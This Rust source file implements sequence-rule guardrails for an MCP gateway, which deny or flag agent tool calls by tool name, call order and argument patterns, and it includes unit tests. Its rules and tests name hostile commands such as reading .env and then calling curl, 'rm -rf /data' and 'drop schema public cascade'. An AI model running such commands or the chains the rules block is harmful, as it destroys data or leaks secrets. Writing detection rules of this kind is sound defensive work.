//! Declarative sequence rules over the recorded `tools/call` chain.
//!
//! [`crate::mcp::history`] records the calls that came before the current request and
//! exposes them to CEL as `mcp.history`. That is flexible but moves the whole rule
//! language into every policy expression. This module provides the same three rule
//! shapes the anomaly model is defined on — a banned tool, a banned pair, and a banned
//! pattern — as first-class configuration, evaluated in Rust against the same snapshot:
//!
//! * [`SequenceRule::DenyTool`] — the tool may never be called;
//! * [`SequenceRule::DenyAfter`] — `after` is denied once `before` appears earlier in
//!   the chain (order-only, not necessarily adjacent);
//! * [`SequenceRule::DenyPattern`] — the call is denied when the chain *ends* with
//!   `sequence`, i.e. the current call completes the pattern.
//!
//! Matching the tail (rather than anywhere) keeps detection tied to the step that
//! completes the violation: an earlier occurrence would already have been denied, so
//! the detection step is exactly the first completing step. That property is what makes
//! step-level metrics (detection step vs. divergence step) meaningful.
//!
//! Rules are data, not code: they are validated at config load and evaluated without
//! allocating a CEL context. With the default 64-entry history a check is a bounded
//! linear scan, so the cost does not grow with session length.
//!
//! # Argument predicates
//!
//! Every tool name may be written in two forms. The bare form matches by name only:
//!
//! ```yaml
//! - denyTool: shell.exec
//! ```
//!
//! The detailed form adds predicates over the call's `arguments`:
//!
//! ```yaml
//! - denyTool:
//!     name: shell.exec
//!     arguments:
//!     - field: command
//!       contains: "DROP SCHEMA"
//!     - field: command
//!       regex: '(?i)\btruncate\s'
//! ```
//!
//! All predicates of a rule must match. `contains` is a case-insensitive substring
//! test, `regex` is a Rust `regex` match against the field rendered as text; a missing
//! field never matches.
//!
//! Both sides of a chain accept the detailed form, so a rule can constrain the earlier call as
//! well as the completing one. This is what makes chains work on agents that reach everything
//! through a single tool:
//!
//! ```yaml
//! - denyAfter:
//!     before:
//!       name: shell.exec
//!       arguments:
//!       - field: command
//!         contains: "cat .env"
//!     after:
//!       name: shell.exec
//!       arguments:
//!       - field: command
//!         contains: "curl"
//! ```
//!
//! The completing call is matched against its live arguments; earlier calls are matched
//! against the bounded snapshot each [`CallRecord`] keeps (top-level scalar fields, truncated
//! values, [`crate::mcp::history::MAX_ARG_TOTAL_CHARS`] per call). A field that did not fit the
//! snapshot cannot match, so a chain silently misses rather than accusing the wrong call.
//!
//! `action: flag` reports a match through `mcpGuardrails.anomaly` (visible to access-log
//! CEL) and lets the call through; `action: reject` (the default) denies it.

use std::sync::Arc;

use agent_core::prelude::Strng;
use once_cell::sync::OnceCell;
use parking_lot::Mutex;
use regex::Regex;
use rmcp::model::ErrorData;
use serde_json::json;

use crate::mcp::MCPInfo;
use crate::mcp::guardrails::McpGuardrailsDynamicMetadata;
use crate::mcp::guardrails::client::PERMISSION_DENIED;
use crate::mcp::guardrails::pattern::{
	AtomEval, AtomPool, CompiledPattern, PatternState, RuleSpec, legacy_pattern,
};
use crate::mcp::guardrails::soft::{CompiledSoft, SoftConfig, SoftDrift, SoftEvent};
use crate::mcp::history::{CallArgs, CallRecord, McpSessionScope};
use crate::mcp::upstream::IncomingRequestContext;
use crate::{apply, schema, schema_enum};

/// Ordered rules plus the action taken when one matches.
#[apply(schema!)]
#[derive(Default)]
pub struct SequenceProcessor {
	/// Rules are tried in order. A matching `reject` rule always wins over a matching
	/// `flag` rule; among rules of the same action the first one in order wins.
	#[serde(default)]
	pub rules: Vec<RuleEntry>,
	/// What to do on a match. Defaults to `reject`.
	#[serde(default)]
	pub action: SequenceAction,
	/// Optional soft-drift layer: abstraction α, reference profile and threshold.
	#[serde(default)]
	pub soft: Option<SoftConfig>,
	/// Compiled rules, built lazily on first use. Not part of the configuration.
	#[serde(skip)]
	#[cfg_attr(feature = "schema", schemars(skip))]
	pub(crate) compiled: Arc<OnceCell<Arc<CompiledPolicy>>>,
}

/// One sequence rule. Externally tagged, so the YAML is `denyTool: name`,
/// `denyAfter: {before: a, after: b}`, `denyPattern: [a, b, c]`.
#[apply(schema!)]
pub enum SequenceRule {
	/// The agent may never call this tool.
	DenyTool(ToolMatch),
	/// Deny `after` once `before` was called earlier in the same session.
	///
	/// Both sides accept the detailed form, so `before` can be constrained by the arguments
	/// recorded in the history: `{name: shell.exec, arguments: [{field: command, contains: "cat .env"}]}`.
	DenyAfter { before: ToolMatch, after: ToolMatch },
	/// Deny the call that makes the chain end with this sequence.
	DenyPattern(Vec<ToolMatch>),
}

#[apply(schema_enum!)]
#[derive(Default)]
pub enum SequenceAction {
	/// Reject the call with a JSON-RPC permission error.
	#[default]
	Reject,
	/// Record the match in `mcpGuardrails.anomaly` and allow the call.
	Flag,
}

/// One entry of `SequenceProcessor::rules`: either a v1 rule or a v2 pattern rule.
#[cfg_attr(feature = "schema", derive(schemars::JsonSchema))]
#[derive(Debug, Clone, serde::Deserialize, serde::Serialize)]
#[serde(untagged)]
pub enum RuleEntry {
	/// v2 rule: `{id?, severity?, action?, when: ...}`.
	Spec(RuleSpec),
	/// v1 rule: `denyTool`, `denyAfter` or `denyPattern`.
	Legacy(SequenceRule),
}

impl RuleEntry {
	/// Human-readable form used in rejection messages, flag metadata and logs.
	pub fn describe(&self) -> String {
		match self {
			RuleEntry::Spec(spec) => spec.when.describe(),
			RuleEntry::Legacy(rule) => rule.describe(),
		}
	}

	/// Every tool matcher in this rule, for config validation.
	pub fn tool_matches(&self) -> Vec<&ToolMatch> {
		match self {
			RuleEntry::Spec(spec) => spec.when.tool_matches(),
			RuleEntry::Legacy(rule) => rule.tool_matches(),
		}
	}
}

impl From<SequenceRule> for RuleEntry {
	fn from(rule: SequenceRule) -> Self {
		RuleEntry::Legacy(rule)
	}
}

impl From<RuleSpec> for RuleEntry {
	fn from(spec: RuleSpec) -> Self {
		RuleEntry::Spec(spec)
	}
}

/// Stable fingerprint of a sequence policy: rule contents plus the processor default action.
pub type PolicyFingerprint = u64;

/// One rule with its compiled automaton and resolved action.
#[derive(Debug)]
pub struct CompiledRule {
	pub id: String,
	pub action: SequenceAction,
	pub description: String,
	pub pattern: CompiledPattern,
}

/// Result of evaluating all rules of a policy in one slot.
#[derive(Debug)]
pub struct PolicyStep {
	/// Next state of every rule; never applied unless the whole request commits.
	pub next_states: Vec<PatternState>,
	/// Index of the first `reject` rule that fired; takes priority over any flag.
	pub reject: Option<usize>,
	/// Index of the first `flag` rule that fired, when no reject rule did.
	pub flag: Option<usize>,
}

/// Compiled sequence policy shared by all sessions through an `Arc`.
#[derive(Debug)]
pub struct CompiledPolicy {
	pub fingerprint: PolicyFingerprint,
	pub atoms: AtomPool,
	pub rules: Vec<CompiledRule>,
	pub warnings: Vec<String>,
	pub soft: Option<CompiledSoft>,
}

impl CompiledPolicy {
	/// Compiles every rule into the shared atom pool. Rules with an invalid pattern are skipped
	/// with a warning, matching v1 behavior where an unusable predicate never matches.
	pub fn compile(entries: &[RuleEntry], default_action: SequenceAction) -> Self {
		Self::compile_with_soft(entries, default_action, None)
	}

	/// Compiles hard rules and, when configured, the soft-drift layer.
	pub fn compile_with_soft(
		entries: &[RuleEntry],
		default_action: SequenceAction,
		soft: Option<&SoftConfig>,
	) -> Self {
		let fingerprint = policy_fingerprint(entries, default_action);
		let mut atoms = AtomPool::new();
		let mut rules = Vec::new();
		let mut warnings = Vec::new();
		for (index, entry) in entries.iter().enumerate() {
			let (id, action, description, pattern) = match entry {
				RuleEntry::Legacy(rule) => {
					let Some(pattern) = legacy_pattern(rule) else {
						warnings.push(format!(
							"mcpGuardrails: sequence rule rule_{index} has no v2 pattern; skipped"
						));
						continue;
					};
					(
						format!("rule_{index}"),
						default_action,
						rule.describe(),
						pattern,
					)
				},
				RuleEntry::Spec(spec) => (
					spec.id.clone().unwrap_or_else(|| format!("rule_{index}")),
					spec.action.unwrap_or(default_action),
					spec.when.describe(),
					spec.when.clone(),
				),
			};
			match CompiledPattern::compile(&pattern, &mut atoms) {
				Ok(pattern) => rules.push(CompiledRule {
					id,
					action,
					description,
					pattern,
				}),
				Err(error) => warnings.push(format!(
					"mcpGuardrails: sequence rule {id} skipped: {error}"
				)),
			}
		}
		let soft = match soft {
			Some(config) => match CompiledSoft::compile(config) {
				Ok(compiled) => Some(compiled),
				Err(error) => {
					warnings.push(format!("mcpGuardrails: soft profile disabled: {error}"));
					None
				},
			},
			None => None,
		};
		Self {
			fingerprint,
			atoms,
			rules,
			warnings,
			soft,
		}
	}

	/// Classifies a call for the soft layer, when one is configured.
	pub fn soft_event(&self, tool: &str, arguments: Option<&serde_json::Value>) -> Option<SoftEvent> {
		self
			.soft
			.as_ref()
			.map(|soft| soft.classify(tool, arguments))
	}

	/// Initial state of every rule.
	pub fn initial_states(&self) -> Vec<PatternState> {
		self
			.rules
			.iter()
			.map(|rule| rule.pattern.initial_state())
			.collect()
	}

	/// Evaluates every rule from the given states. `reject` has strict priority over `flag`.
	pub fn evaluate(&self, states: &[PatternState], eval: &AtomEval) -> PolicyStep {
		let mut next_states = Vec::with_capacity(self.rules.len());
		let mut reject = None;
		let mut flag = None;
		for (index, rule) in self.rules.iter().enumerate() {
			let (next, fired) = match states.get(index) {
				Some(state) => rule.pattern.step(state, eval),
				None => rule.pattern.step(&rule.pattern.initial_state(), eval),
			};
			next_states.push(next);
			if fired {
				match rule.action {
					SequenceAction::Reject => {
						if reject.is_none() {
							reject = Some(index);
						}
					},
					SequenceAction::Flag => {
						if flag.is_none() {
							flag = Some(index);
						}
					},
				}
			}
		}
		PolicyStep {
			next_states,
			reject,
			flag,
		}
	}
}

fn policy_fingerprint(entries: &[RuleEntry], default_action: SequenceAction) -> u64 {
	let bytes = serde_json::to_vec(&(entries, default_action)).unwrap_or_default();
	let mut hash = 0xcbf29ce484222325u64;
	for byte in bytes {
		hash ^= u64::from(byte);
		hash = hash.wrapping_mul(0x100000001b3);
	}
	hash
}

/// Phase-1 result for one sequence processor: the commit to re-evaluate later.
#[derive(Clone)]
pub struct PendingSequenceCommit {
	pub policy: Arc<CompiledPolicy>,
	pub eval: AtomEval,
	pub tool: Strng,
	pub expected_revision: u64,
	pub soft_event: Option<SoftEvent>,
	pub soft_expected_revision: Option<u64>,
}

/// Request-scoped collection of pending commits from all sequence processors.
#[derive(Clone, Default)]
pub struct PendingSequenceCommits {
	commits: Arc<Mutex<Vec<PendingSequenceCommit>>>,
}

impl PendingSequenceCommits {
	pub fn push(&self, commit: PendingSequenceCommit) {
		self.commits.lock().push(commit);
	}

	pub fn take(&self) -> Vec<PendingSequenceCommit> {
		std::mem::take(&mut *self.commits.lock())
	}
}

/// A flag match with the chain step at which it happened.
#[derive(Debug, Clone)]
pub struct SequenceFlag {
	pub rule_id: String,
	pub description: String,
	pub step: usize,
	pub history_length: usize,
}

/// A rejection returned by the store at either phase.
#[derive(Debug, Clone)]
pub struct SequenceReject {
	pub rule_id: String,
	pub description: String,
	pub raced: bool,
}

/// Result of Phase 1 (`evaluate_sequence`).
pub enum SequenceEvaluation {
	Pending {
		commit: PendingSequenceCommit,
		flag: Option<SequenceFlag>,
		soft_drift: Option<SoftDrift>,
	},
	Rejected(SequenceReject),
}

/// Result of a successful Phase 2 commit.
#[derive(Debug, Clone, Default)]
pub struct SequenceCommit {
	/// Final flags of this call, used to overwrite the tentative Phase-1 metadata.
	pub flags: Vec<SequenceFlag>,
	/// Final soft-drift report of this call, when one is configured and the score exceeds θ.
	pub soft_drift: Option<SoftDrift>,
}

/// A tool name, optionally constrained by predicates over the call's arguments.
#[cfg_attr(feature = "schema", derive(schemars::JsonSchema))]
#[derive(Debug, Clone, serde::Deserialize, serde::Serialize)]
#[serde(untagged)]
pub enum ToolMatch {
	/// Bare name: `denyTool: shell.exec`.
	Name(String),
	/// Name plus argument predicates: `denyTool: {name: ..., arguments: [...]}`.
	Detailed(ToolMatchDetail),
}

#[cfg_attr(feature = "schema", derive(schemars::JsonSchema))]
#[derive(Debug, Clone, serde::Deserialize, serde::Serialize)]
#[serde(deny_unknown_fields)]
pub struct ToolMatchDetail {
	/// Tool name in the target's own namespace.
	pub name: String,
	/// Predicates over `arguments`; an empty list behaves like the bare form.
	#[serde(default)]
	pub arguments: Vec<ArgumentPredicate>,
}

/// One predicate over a field of the call's `arguments`.
#[cfg_attr(feature = "schema", derive(schemars::JsonSchema))]
#[derive(Debug, Clone, Default, serde::Deserialize, serde::Serialize)]
#[serde(deny_unknown_fields)]
pub struct ArgumentPredicate {
	/// Top-level field of `arguments` to test, e.g. `command` or `path`.
	pub field: String,
	/// Case-insensitive substring the field must contain.
	#[serde(default, skip_serializing_if = "Option::is_none")]
	pub contains: Option<String>,
	/// Regular expression the field must match (Rust `regex` syntax).
	#[serde(default, skip_serializing_if = "Option::is_none")]
	pub regex: Option<String>,
	/// Compiled `regex`, filled on first use. Not part of the configuration. `Arc` keeps
	/// cloning a rule cheap and lets all clones share one compiled expression.
	#[serde(skip)]
	#[cfg_attr(feature = "schema", schemars(skip))]
	compiled: Arc<OnceCell<Option<Regex>>>,
}

impl From<&str> for ToolMatch {
	fn from(name: &str) -> Self {
		ToolMatch::Name(name.to_string())
	}
}

impl From<String> for ToolMatch {
	fn from(name: String) -> Self {
		ToolMatch::Name(name)
	}
}

impl ToolMatch {
	/// The tool name this matcher applies to.
	pub fn name(&self) -> &str {
		match self {
			ToolMatch::Name(name) => name,
			ToolMatch::Detailed(detail) => &detail.name,
		}
	}

	/// Argument predicates; empty for the bare form.
	pub fn predicates(&self) -> &[ArgumentPredicate] {
		match self {
			ToolMatch::Name(_) => &[],
			ToolMatch::Detailed(detail) => &detail.arguments,
		}
	}

	/// Name equality plus every argument predicate, when the rule has any.
	pub(crate) fn matches(&self, tool: &str, arguments: Option<&serde_json::Value>) -> bool {
		if self.name() != tool {
			return false;
		}
		self
			.predicates()
			.iter()
			.all(|predicate| predicate.matches(arguments))
	}

	/// Same match, against a call recorded earlier in the chain.
	fn matches_snapshot(&self, tool: &str, arguments: &CallArgs) -> bool {
		if self.name() != tool {
			return false;
		}
		self
			.predicates()
			.iter()
			.all(|predicate| predicate.matches_snapshot(arguments))
	}

	/// Human-readable form used in rejection messages, flag metadata and logs.
	pub(crate) fn describe(&self) -> String {
		let mut out = self.name().to_string();
		for predicate in self.predicates() {
			if let Some(needle) = &predicate.contains {
				out.push_str(&format!("{{{}~{needle:?}}}", predicate.field));
			}
			if let Some(pattern) = &predicate.regex {
				out.push_str(&format!("{{{}~={pattern:?}}}", predicate.field));
			}
		}
		out
	}
}

impl ArgumentPredicate {
	/// Builds a predicate from its configuration.
	///
	/// The compiled regex is filled on first use, so callers never pass it.
	pub fn new(field: impl Into<String>, contains: Option<String>, regex: Option<String>) -> Self {
		Self {
			field: field.into(),
			contains,
			regex,
			compiled: Arc::new(OnceCell::new()),
		}
	}

	/// Whether the predicate holds for these arguments.
	fn matches(&self, arguments: Option<&serde_json::Value>) -> bool {
		let Some(value) = arguments.and_then(|arguments| arguments.get(&self.field)) else {
			return false;
		};
		// Non-string scalars and containers are matched through their JSON rendering, so a
		// rule can talk about any field without a second syntax.
		let text = match value {
			serde_json::Value::String(text) => text.clone(),
			other => other.to_string(),
		};
		self.matches_text(&text)
	}

	/// Same predicate, evaluated against a snapshot recorded earlier in the chain.
	fn matches_snapshot(&self, arguments: &CallArgs) -> bool {
		match arguments.get(&self.field) {
			Some(text) => self.matches_text(text),
			// The field was dropped by the size limits, so the rule cannot match it. Better to
			// miss than to guess: a false accusation is worse than a missed detection here.
			None => false,
		}
	}

	fn matches_text(&self, text: &str) -> bool {
		if self.contains.is_none() && self.regex.is_none() {
			// A predicate with no matcher can never hold; `warnings` reports it at load.
			return false;
		}
		if let Some(needle) = &self.contains {
			// Case-insensitive: commands and paths are written both ways in real traffic.
			if !text.to_lowercase().contains(&needle.to_lowercase()) {
				return false;
			}
		}
		if let Some(pattern) = &self.regex {
			let compiled = self.compiled.get_or_init(|| match Regex::new(pattern) {
				Ok(regex) => Some(regex),
				Err(error) => {
					tracing::warn!(
						field = %self.field,
						pattern,
						%error,
						"mcpGuardrails: invalid regex in a sequence rule; the predicate never matches"
					);
					None
				},
			});
			match compiled {
				Some(regex) if regex.is_match(text) => {},
				_ => return false,
			}
		}
		true
	}
}

impl SequenceRule {
	/// Human-readable form used in rejection messages, flag metadata and logs.
	pub fn describe(&self) -> String {
		match self {
			SequenceRule::DenyTool(tool) => format!("denyTool({})", tool.describe()),
			SequenceRule::DenyAfter { before, after } => {
				format!("denyAfter({} -> {})", before.describe(), after.describe())
			},
			SequenceRule::DenyPattern(sequence) => {
				let rendered = sequence
					.iter()
					.map(ToolMatch::describe)
					.collect::<Vec<_>>()
					.join(" -> ");
				format!("denyPattern({rendered})")
			},
		}
	}

	/// Every tool matcher in this rule, for config validation.
	pub fn tool_matches(&self) -> Vec<&ToolMatch> {
		match self {
			SequenceRule::DenyTool(tool) => vec![tool],
			SequenceRule::DenyAfter { before, after } => vec![before, after],
			SequenceRule::DenyPattern(sequence) => sequence.iter().collect(),
		}
	}

	/// Whether this rule matches the call `tool` given the chain recorded before it.
	pub fn matches(
		&self,
		tool: &str,
		arguments: Option<&serde_json::Value>,
		history: &[CallRecord],
	) -> bool {
		match self {
			SequenceRule::DenyTool(banned) => banned.matches(tool, arguments),
			SequenceRule::DenyAfter { before, after } => {
				after.matches(tool, arguments)
					&& history
						.iter()
						.any(|record| before.matches_snapshot(&record.tool, &record.args))
			},
			SequenceRule::DenyPattern(sequence) => {
				!sequence.is_empty() && chain_ends_with(history, tool, arguments, sequence)
			},
		}
	}
}

impl SequenceProcessor {
	/// Compiled policy, built once and shared by every session.
	pub(crate) fn compiled(&self) -> Arc<CompiledPolicy> {
		self
			.compiled
			.get_or_init(|| {
				Arc::new(CompiledPolicy::compile_with_soft(
					&self.rules,
					self.action,
					self.soft.as_ref(),
				))
			})
			.clone()
	}

	/// Config-load warnings for rules that can never match.
	pub fn warnings(&self) -> Vec<String> {
		let mut out = Vec::new();
		for rule in &self.rules {
			for matcher in rule.tool_matches() {
				for (index, predicate) in matcher.predicates().iter().enumerate() {
					let label = rule.describe();
					if predicate.contains.is_none() && predicate.regex.is_none() {
						out.push(format!(
							"mcpGuardrails: sequence rule {label} has a predicate #{index} on field {:?} with neither `contains` nor `regex`; it never matches",
							predicate.field
						));
					}
					if let Some(pattern) = &predicate.regex {
						if let Err(error) = Regex::new(pattern) {
							out.push(format!(
								"mcpGuardrails: sequence rule {label} has an invalid regex {pattern:?}: {error}"
							));
						}
					}
				}
			}
		}
		out.extend(self.compiled().warnings.iter().cloned());
		out
	}
}

/// Whether `history ++ [tool]` ends with `sequence`.
///
/// Earlier elements are matched against the recorded snapshot (name plus any predicates); the
/// final element is the call being decided, so its predicates apply to the live arguments.
fn chain_ends_with(
	history: &[CallRecord],
	tool: &str,
	arguments: Option<&serde_json::Value>,
	sequence: &[ToolMatch],
) -> bool {
	let chain_len = history.len() + 1;
	if sequence.len() > chain_len {
		return false;
	}
	let offset = chain_len - sequence.len();
	for (index, expected) in sequence.iter().enumerate() {
		let position = offset + index;
		if position < history.len() {
			let record = &history[position];
			if !expected.matches_snapshot(&record.tool, &record.args) {
				return false;
			}
		} else if !expected.matches(tool, arguments) {
			return false;
		}
	}
	true
}

/// Evaluates the rules for this call (Phase 1 of the two-phase session commit).
///
/// A `reject` is returned immediately and no session state changes. For a pass or flag the
/// pending commit is stored in request extensions and is committed only after all authorization
/// policies allow the call. A tentative flag is published for CEL now and corrected at commit
/// time. The check is skipped when the request carries no tool information or no session scope.
pub fn check(
	processor: &SequenceProcessor,
	method: &str,
	params: Option<&serde_json::Value>,
	req_ctx: &mut IncomingRequestContext,
) -> Option<ErrorData> {
	if method != "tools/call" {
		return None;
	}
	// The call site passes the parsed `tools/call` params. The `MCPInfo` extension is only
	// populated when some CEL expression needs MCP attributes, so a config with sequence
	// rules and no CEL expressions has no `MCPInfo` at all.
	let arguments = params.and_then(|params| params.get("arguments"));
	let tool = params
		.and_then(|params| params.get("name"))
		.and_then(serde_json::Value::as_str)
		.map(str::to_owned)
		.or_else(|| {
			req_ctx
				.extensions()
				.get::<MCPInfo>()
				.and_then(|info| info.tool.as_ref())
				.map(|info| info.name.clone())
		});
	let Some(tool) = tool else {
		tracing::debug!(
			method,
			"mcpGuardrails: sequence rules skipped, tool name is not available"
		);
		return None;
	};
	let tool = tool.as_str();
	let Some(scope) = req_ctx.extensions().get::<Arc<McpSessionScope>>().cloned() else {
		tracing::debug!(
			tool,
			"mcpGuardrails: sequence rules skipped, no session scope on this request"
		);
		return None;
	};

	let policy = processor.compiled();
	if policy.rules.is_empty() && policy.soft.is_none() {
		return None;
	}
	let eval = policy.atoms.evaluate(tool, arguments);
	let soft_event = policy.soft_event(tool, arguments);
	let tool_name: Strng = tool.to_string().into();
	match scope
		.store
		.evaluate_sequence(&scope.key, policy, eval, tool_name, soft_event)
	{
		SequenceEvaluation::Rejected(reject) => Some(reject_error_data(&reject.description)),
		SequenceEvaluation::Pending {
			commit,
			flag,
			soft_drift,
		} => {
			if let Some(flag) = &flag {
				tracing::warn!(
					tool,
					rule = %flag.description,
					step = flag.step,
					"mcpGuardrails: sequence rule flagged a call"
				);
				publish_anomaly(req_ctx, Some(flag_payload(flag, tool)));
				req_ctx.extensions_mut().insert(SequenceTentativeAnomaly);
			}
			if let Some(drift) = &soft_drift {
				tracing::warn!(
					tool,
					profile = %drift.profile_hash,
					score = drift.score,
					threshold = drift.threshold,
					unknown_symbol = drift.unknown_symbol,
					"mcpGuardrails: soft drift flagged a call"
				);
				publish_soft_drift(req_ctx, Some(soft_drift_payload(drift)));
				req_ctx.extensions_mut().insert(SequenceTentativeSoftDrift);
			}
			let pending = req_ctx
				.extensions()
				.get::<PendingSequenceCommits>()
				.cloned()
				.unwrap_or_default();
			pending.push(commit);
			req_ctx.extensions_mut().insert(pending);
			None
		},
	}
}

/// Builds the JSON-RPC permission error used by both the Phase-1 check and the Phase-2 commit.
pub(crate) fn reject_error_data(description: &str) -> ErrorData {
	ErrorData::new(
		PERMISSION_DENIED,
		format!("sequence policy denied: {description}"),
		None,
	)
}

/// Builds the `mcpGuardrails.anomaly` payload for a committed or tentative flag match.
pub(crate) fn flag_payload(flag: &SequenceFlag, tool: &str) -> serde_json::Value {
	json!({
		"rule": flag.description,
		"tool": tool,
		"step": flag.step,
		"historyLength": flag.history_length,
	})
}

/// Builds the `mcpGuardrails.softDrift` payload for a committed or tentative drift report.
pub(crate) fn soft_drift_payload(drift: &SoftDrift) -> serde_json::Value {
	json!({
		"profileHash": drift.profile_hash,
		"score": drift.score,
		"threshold": drift.threshold,
		"symbol": drift.symbol,
		"unknownSymbol": drift.unknown_symbol,
	})
}

/// Sets (`Some`) or clears (`None`) `mcpGuardrails.anomaly` in the CEL metadata and the
/// access-log snapshot, the same channel remote processors use for their metadata.
pub(crate) fn publish_anomaly(
	req_ctx: &mut IncomingRequestContext,
	payload: Option<serde_json::Value>,
) {
	publish_metadata(req_ctx, "anomaly", payload);
}

/// Sets (`Some`) or clears (`None`) `mcpGuardrails.softDrift`.
pub(crate) fn publish_soft_drift(
	req_ctx: &mut IncomingRequestContext,
	payload: Option<serde_json::Value>,
) {
	publish_metadata(req_ctx, "softDrift", payload);
}

fn publish_metadata(
	req_ctx: &mut IncomingRequestContext,
	key: &str,
	payload: Option<serde_json::Value>,
) {
	let mut metadata = req_ctx
		.extensions()
		.get::<McpGuardrailsDynamicMetadata>()
		.cloned()
		.unwrap_or_default();
	match payload {
		Some(payload) => {
			metadata.0.insert(key.to_string(), payload);
		},
		None => {
			metadata.0.remove(key);
		},
	}
	// The access-log snapshot is taken before guardrails run, so update the log copy too.
	if let Some(log) = req_ctx
		.extensions()
		.get::<crate::telemetry::log::McpGuardrailsLog>()
	{
		log.store(Some(metadata.clone()));
	}
	req_ctx.extensions_mut().insert(metadata);
}

/// Marker recording that Phase 1 published a tentative sequence flag, so Phase 2 knows it may
/// need to overwrite or clear that entry without touching anomalies set by other processors.
#[derive(Clone)]
struct SequenceTentativeAnomaly;

#[derive(Clone)]
struct SequenceTentativeSoftDrift;

pub(crate) fn had_tentative_anomaly(req_ctx: &IncomingRequestContext) -> bool {
	req_ctx
		.extensions()
		.get::<SequenceTentativeAnomaly>()
		.is_some()
}

pub(crate) fn clear_tentative_anomaly(req_ctx: &mut IncomingRequestContext) {
	req_ctx
		.extensions_mut()
		.remove::<SequenceTentativeAnomaly>();
}

pub(crate) fn had_tentative_soft_drift(req_ctx: &IncomingRequestContext) -> bool {
	req_ctx
		.extensions()
		.get::<SequenceTentativeSoftDrift>()
		.is_some()
}

pub(crate) fn clear_tentative_soft_drift(req_ctx: &mut IncomingRequestContext) {
	req_ctx
		.extensions_mut()
		.remove::<SequenceTentativeSoftDrift>();
}

#[cfg(test)]
mod tests {
	use super::*;
	use crate::mcp::guardrails::soft::{
		AlphaConfig, AlphaRule, SoftConfig, SoftProfile, SoftTransition, alpha_hash_hex,
		profile_hash_hex,
	};
	use crate::mcp::history::{CallRecord, HistoryKey, McpHistoryStore};

	fn record(tool: &str) -> CallRecord {
		CallRecord::new("mcp", tool)
	}

	fn chain(tools: &[&str]) -> Vec<CallRecord> {
		tools.iter().map(|tool| record(tool)).collect()
	}

	fn args(value: serde_json::Value) -> serde_json::Value {
		value
	}

	fn detailed(name: &str, field: &str, contains: &str) -> ToolMatch {
		ToolMatch::Detailed(ToolMatchDetail {
			name: name.to_string(),
			arguments: vec![ArgumentPredicate {
				field: field.to_string(),
				contains: Some(contains.to_string()),
				regex: None,
				..Default::default()
			}],
		})
	}

	#[test]
	fn deny_tool_matches_only_that_tool() {
		let rule = SequenceRule::DenyTool("shell_exec".into());
		assert!(rule.matches("shell_exec", None, &[]));
		assert!(!rule.matches("echo", None, &chain(&["shell_exec"])));
	}

	#[test]
	fn deny_after_matches_any_earlier_occurrence() {
		let rule = SequenceRule::DenyAfter {
			before: "fs.read".into(),
			after: "http.post".into(),
		};
		assert!(rule.matches("http.post", None, &chain(&["fs.read"])));
		assert!(rule.matches("http.post", None, &chain(&["a", "fs.read", "b"])));
		assert!(!rule.matches("http.post", None, &chain(&["fs.write"])));
		assert!(!rule.matches("http.get", None, &chain(&["fs.read"])));
	}

	#[test]
	fn deny_pattern_matches_the_chain_tail() {
		let rule = SequenceRule::DenyPattern(vec![
			"fs.read".into(),
			"archive.create".into(),
			"http.post".into(),
		]);
		assert!(rule.matches("http.post", None, &chain(&["fs.read", "archive.create"])));
		assert!(rule.matches(
			"http.post",
			None,
			&chain(&["noise", "fs.read", "archive.create"])
		));
		// The pattern must be contiguous and end at the current call.
		assert!(!rule.matches(
			"http.post",
			None,
			&chain(&["fs.read", "noise", "archive.create"])
		));
		assert!(!rule.matches("archive.create", None, &chain(&["fs.read"])));
	}

	#[test]
	fn deny_pattern_longer_than_the_chain_cannot_match() {
		let rule = SequenceRule::DenyPattern(vec!["a".into(), "b".into(), "c".into()]);
		assert!(!rule.matches("c", None, &[]));
		assert!(!rule.matches("b", None, &chain(&["a"])));
	}

	#[test]
	fn deny_pattern_of_one_is_a_tool_ban() {
		let rule = SequenceRule::DenyPattern(vec!["echo".into()]);
		assert!(rule.matches("echo", None, &[]));
		assert!(!rule.matches("increment", None, &[]));
	}

	#[test]
	fn describe_renders_the_rule() {
		assert_eq!(
			SequenceRule::DenyAfter {
				before: "a".into(),
				after: "b".into()
			}
			.describe(),
			"denyAfter(a -> b)"
		);
		assert_eq!(
			SequenceRule::DenyPattern(vec!["a".into(), "b".into()]).describe(),
			"denyPattern(a -> b)"
		);
	}

	#[test]
	fn deny_tool_with_a_contains_predicate() {
		let rule = SequenceRule::DenyTool(detailed("shell.exec", "command", "DROP SCHEMA"));
		let matching = args(json!({"command": "psql -c 'drop schema public cascade'"}));
		let unrelated = args(json!({"command": "psql -c 'select 1'"}));
		assert!(rule.matches("shell.exec", Some(&matching), &[]));
		// Case-insensitive, because real commands vary.
		assert!(rule.matches(
			"shell.exec",
			Some(&args(json!({"command": "DROP SCHEMA public"}))),
			&[]
		));
		assert!(!rule.matches("shell.exec", Some(&unrelated), &[]));
		// The name still has to match.
		assert!(!rule.matches("shell.exe", Some(&matching), &[]));
		// A missing field never matches.
		assert!(!rule.matches("shell.exec", Some(&args(json!({"path": "x"}))), &[]));
		assert!(!rule.matches("shell.exec", None, &[]));
	}

	#[test]
	fn deny_tool_with_a_regex_predicate() {
		let rule = SequenceRule::DenyTool(ToolMatch::Detailed(ToolMatchDetail {
			name: "shell.exec".into(),
			arguments: vec![ArgumentPredicate {
				field: "command".into(),
				contains: None,
				regex: Some(r"(?i)\brm\s+-[a-z]*[rf]".into()),
				..Default::default()
			}],
		}));
		assert!(rule.matches(
			"shell.exec",
			Some(&args(json!({"command": "rm -rf /data"}))),
			&[]
		));
		assert!(!rule.matches(
			"shell.exec",
			Some(&args(json!({"command": "rm data.txt"}))),
			&[]
		));
	}

	#[test]
	fn a_predicate_without_a_matcher_never_matches() {
		let rule = SequenceRule::DenyTool(ToolMatch::Detailed(ToolMatchDetail {
			name: "shell.exec".into(),
			arguments: vec![ArgumentPredicate {
				field: "command".into(),
				contains: None,
				regex: None,
				..Default::default()
			}],
		}));
		assert!(!rule.matches(
			"shell.exec",
			Some(&args(json!({"command": "anything"}))),
			&[]
		));
		// No matcher means no constraint suffix in the rendered rule.
		assert_eq!(rule.describe(), "denyTool(shell.exec)");
	}

	#[test]
	fn an_invalid_regex_does_not_panic() {
		let rule = SequenceRule::DenyTool(ToolMatch::Detailed(ToolMatchDetail {
			name: "shell.exec".into(),
			arguments: vec![ArgumentPredicate {
				field: "command".into(),
				contains: None,
				regex: Some("(".into()),
				..Default::default()
			}],
		}));
		assert!(!rule.matches("shell.exec", Some(&args(json!({"command": "("}))), &[]));
	}

	#[test]
	fn warnings_report_unusable_predicates() {
		let processor = SequenceProcessor {
			rules: vec![
